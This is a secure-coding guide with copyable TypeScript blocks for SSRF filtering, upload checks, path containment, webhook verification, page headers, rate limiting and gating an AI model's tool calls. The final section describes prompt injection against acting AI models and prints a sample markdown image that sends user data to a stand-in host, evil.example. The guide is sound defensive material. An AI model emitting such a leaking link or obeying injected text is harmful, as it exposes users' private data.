# Close the hole: code to copy

For a hole you found, or one you're about to open. **Look in the project first:** its framework may already do this, and two half-used ways are worse than one. Take only the block you need,
fit the names, bring a test that tries the attack. TypeScript for Node 22 or later, nothing to install. Another language? Keep the rule above each block and write it the way that language does.

| You're adding | What goes wrong | Block |
|---|---|---|
| The server opens an address someone typed: a webhook, a link preview, "import from a link" | It's pointed at your own network, or at the cloud's address that hands out keys | `outbound.ts` |
| Uploads | A web page dressed as a picture runs on your site | `upload.ts` |
| A file name or folder that came from data, above all before deleting | `../`, a link, or an empty name that means the whole folder | `inside.ts` |
| A webhook coming in | Anyone can send one, or send a real one again | `webhook.ts` |
| Pages behind a sign-in | Injected script runs, or another site presses the buttons | `page-safety.ts` |
| Sign-in, codes, resets | Guessing, on one account or across thousands | `tries.ts` |
| An AI model that can act | Text it reads tells it what to do | `tools.ts` |
| Records, links people type, error messages | Someone else's record, `javascript:`, a secret in an error | `server-safety.ts` in the full skill's `patterns` guide |

There's no block for passwords, sign-in or payments, on purpose: use the service or library the project already has.

## The server opens an address

Checking the address and then opening it leaves a gap: the name can point somewhere else a moment later. So check inside the connection, on the very address it's about to use.

```ts
// outbound.ts
import { lookup as systemLookup } from 'node:dns';
import { request, type RequestOptions } from 'node:https';
import { BlockList, isIP } from 'node:net';

const no = new BlockList();
for (const [net, bits] of [['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8], ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.0.0.0', 24],
  ['192.0.2.0', 24], ['192.88.99.0', 24], ['192.168.0.0', 16], ['198.18.0.0', 15], ['198.51.100.0', 24], ['203.0.113.0', 24], ['224.0.0.0', 3]] as const) no.addSubnet(net, bits, 'ipv4');
for (const [net, bits] of [['2001::', 23], ['2001:db8::', 32], ['2002::', 16], ['3fff::', 20]] as const) no.addSubnet(net, bits, 'ipv6');
const open6 = new BlockList();
open6.addSubnet('2000::', 3, 'ipv6'); // everything public in IPv6 is in here, so the rest is refused without a list

export function isPublic(address: string): boolean {
  const kind = isIP(address);
  if (kind === 4) return !no.check(address, 'ipv4');
  return kind === 6 && open6.check(address, 'ipv6') && !no.check(address, 'ipv6');
}

/** Give this to any client that takes a `lookup`. One private answer refuses them all. */
export const publicOnly = (find: Function = systemLookup) => (host: string, options: any, done: Function) =>
  find(host, { ...options, all: true }, (e: Error | null, found: { address: string; family: number }[]) => {
    if (e) return done(e);
    if (!found.length || found.some((f) => !isPublic(f.address))) return done(new Error('That address is not allowed'));
    return options.all ? done(null, found) : done(null, found[0]!.address, found[0]!.family);
  });

/** Follows no redirects: each new address would need the same check. */
export function openPublic(typed: string, { bytes = 1_000_000, seconds = 10, ...more }: { bytes?: number; seconds?: number } & RequestOptions = {}): Promise<{ status: number; body: Buffer }> {
  const url = new URL(typed);
  const host = url.hostname.replace(/^\[|\]$/g, '');
  if (url.protocol !== 'https:' || url.username || url.password) return Promise.reject(new Error('Only plain https addresses'));
  if (isIP(host) && !isPublic(host)) return Promise.reject(new Error('That address is not allowed')); // a bare number never reaches lookup
  return new Promise((done, fail) => {
    const r = request(url, { lookup: publicOnly() as any, agent: false, signal: AbortSignal.timeout(seconds * 1000), ...more }, (answer) => {
      const parts: Buffer[] = [];
      let size = 0;
      answer.on('data', (part: Buffer) => {
        size += part.length;
        if (size <= bytes) return void parts.push(part);
        fail(new Error('Too big'));
        r.destroy();
      });
      answer.on('end', () => done({ status: answer.statusCode ?? 0, body: Buffer.concat(parts) }));
      answer.on('error', fail);
    });
    r.on('error', fail);
    r.end();
  });
}
```

Know the few places it should reach? A fixed list of hosts is stronger still. Never show the answer or the error of the inside network to the person who typed the address. Behind a proxy that looks names up itself, this
check never sees the address, so put the rule in the proxy.

## Uploads

The name and the type come from the sender, so they prove nothing. Look at the first bytes, then choose the name and type yourself.

```ts
// upload.ts
import { randomUUID } from 'node:crypto';

const KINDS = [
  { type: 'image/png', end: 'png', at: 0, bytes: [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a] },
  { type: 'image/jpeg', end: 'jpg', at: 0, bytes: [0xff, 0xd8, 0xff] },
  { type: 'image/webp', end: 'webp', at: 8, bytes: [0x57, 0x45, 0x42, 0x50] },
];

export function acceptPicture(file: Buffer, limit = 5_000_000) {
  if (file.length > limit) throw new Error('That picture is too big'); // set the same limit where the upload arrives, before it's all in memory
  const kind = KINDS.find((k) => k.bytes.every((b, i) => file[k.at + i] === b));
  if (!kind) throw new Error('Only PNG, JPEG and WebP');
  return {
    name: `${randomUUID()}.${kind.end}`,
    headers: { 'Content-Type': kind.type, 'X-Content-Type-Options': 'nosniff', 'Content-Security-Policy': "default-src 'none'; sandbox" },
  };
}
```

A real picture can still have a web page hidden after it, or be small on disk and huge once opened. Read its width and height and refuse too many pixels before you decode it, save a fresh copy, which also drops the place a
photo was taken, and serve uploads from another domain if you can. SVG is a web page: don't take it.

## Paths that came from data, and deleting

```ts
// inside.ts
import { realpath } from 'node:fs/promises';
import { basename, dirname, join, relative, isAbsolute, sep } from 'node:path';

/** The real place of `asked` in `root`, or an error. The root itself never counts, so an empty name can't delete everything. */
export async function inside(root: string, asked: string): Promise<string> {
  const home = await realpath(root); // the root can be behind a link too
  if (!asked || asked.includes('\0') || isAbsolute(asked)) throw new Error('Not a name in this folder');
  const full = join(home, asked);
  const folder = await realpath(dirname(full)); // follows links on the way there, but not the last one: deleting a link deletes only the link
  const place = join(folder, basename(full));
  const way = relative(home, place);
  if (!way || way === '..' || way.startsWith('..' + sep) || isAbsolute(way)) throw new Error('Not a name in this folder');
  return place;
}
```

Reading or writing instead of deleting? The last part may be a link as well, so open it with `O_NOFOLLOW`. Being in the right folder doesn't make it theirs: check in the database who owns it first. If another program can change the folder between
the check and the delete, this isn't enough. When it's refused, stop. Never fall back to a wider folder.

## Webhooks

```ts
// webhook.ts
import { createHmac, timingSafeEqual } from 'node:crypto';

/** `body` is the raw text as it arrived. Parsing it and writing it out again changes it, and the signature fails. */
export function isReal(body: string, sent: { time: string; signature: string }, secret: string, now = Date.now()): boolean {
  if (!secret || !/^\d+$/.test(sent.time) || Math.abs(now / 1000 - Number(sent.time)) > 300) return false; // five minutes either way
  const want = createHmac('sha256', secret).update(`${sent.time}.${body}`).digest();
  const got = Buffer.from(sent.signature, 'hex');
  return got.length === want.length && timingSafeEqual(got, want);
}
```

Each service signs in its own way, so use its library if there is one. A real one can still come twice within those minutes: save its id with a unique key in the same transaction as the work, and answer "fine" to the second.

## Pages behind a sign-in

```ts
// page-safety.ts
/** Make a new nonce for every answer: randomBytes(16).toString('base64'). Put it on your own script tags. */
export const headers = (nonce: string) => ({
  'Content-Security-Policy': `default-src 'self'; script-src 'nonce-${nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`,
  'Strict-Transport-Security': 'max-age=31536000',
  'X-Content-Type-Options': 'nosniff',
  'Referrer-Policy': 'strict-origin-when-cross-origin',
});

/** For every request that changes something, when a cookie says who it is. `own` is your address, such as https://shop.example */
export function fromOurPage(method: string, sent: { site?: string; origin?: string }, own: string): boolean {
  if (['GET', 'HEAD', 'OPTIONS'].includes(method)) return true; // so these may never change anything
  if (sent.site) return sent.site === 'same-origin';            // Sec-Fetch-Site: a page can't fake it
  return sent.origin === own;                                   // older browsers. Neither one there? Refused
}
```

Turn the policy on as `Content-Security-Policy-Report-Only` first, use the app, and fix what it reports. `'unsafe-inline'` for scripts switches most of it off. `Strict-Transport-Security` is hard to take back: start with an hour. Apps and
other servers that sign in without a cookie need another way in than `fromOurPage`.

## Guessing

Count in the database. A number kept in memory starts again with each restart, and each copy of the app has its own.

```ts
// tries.ts
type Query = (sql: string, values: unknown[]) => Promise<{ rows: { n: number }[] }>;
// CREATE TABLE tries (who TEXT, slot BIGINT, n INTEGER NOT NULL, PRIMARY KEY (who, slot))

/** Counts first and asks after, in one step, so ten at the same moment can't all slip through. */
export async function mayTry(query: Query, who: string, limit: number, minutes = 15, now = Date.now()): Promise<boolean> {
  const { rows } = await query(
    'INSERT INTO tries (who, slot, n) VALUES ($1, $2, 1) ON CONFLICT (who, slot) DO UPDATE SET n = tries.n + 1 RETURNING n',
    [who, Math.floor(now / 60_000 / minutes)],
  );
  return Number(rows[0]!.n) <= limit;
}
```

Call it twice, for the account and for the address they come from: `account:<name>` stops many guesses at one person, `from:<address>` stops one guess at many people. Behind a proxy, take the address the proxy adds, not one the visitor can write.
Say the same words, and take the same time, whether or not the account exists. Don't lock an account for good: then anyone can lock anyone out. Delete old rows.

## An AI model that can act

The prompt can't keep a rule. The code between the model and the action can.

```ts
// tools.ts
type Person = { id: string };
type Tool = { check: (input: unknown) => unknown; permanent?: boolean; run: (input: any, as: Person) => Promise<unknown> };

/** `as` comes from the session, never from the model. `confirm` asks the person, showing exactly what will happen. */
export async function useTool(tools: Map<string, Tool>, call: { name: string; input: unknown }, as: Person, confirm: (name: string, input: unknown) => Promise<boolean>): Promise<unknown> {
  const tool = tools.get(call.name);
  if (!tool) throw new Error('No such tool');
  const input = tool.check(call.input); // throws on anything it doesn't know
  if (tool.permanent && !(await confirm(call.name, input))) return { refused: 'The person said no' };
  return tool.run(input, as); // and `run` limits every query to `as.id`
}
```

Three things together make the damage: it reads text from strangers, it can see private data, and it can send something out. Take away one. A picture or a link in its answer counts as sending: `![](https://evil.example/?q=<their data>)` leaks as soon as it's shown.
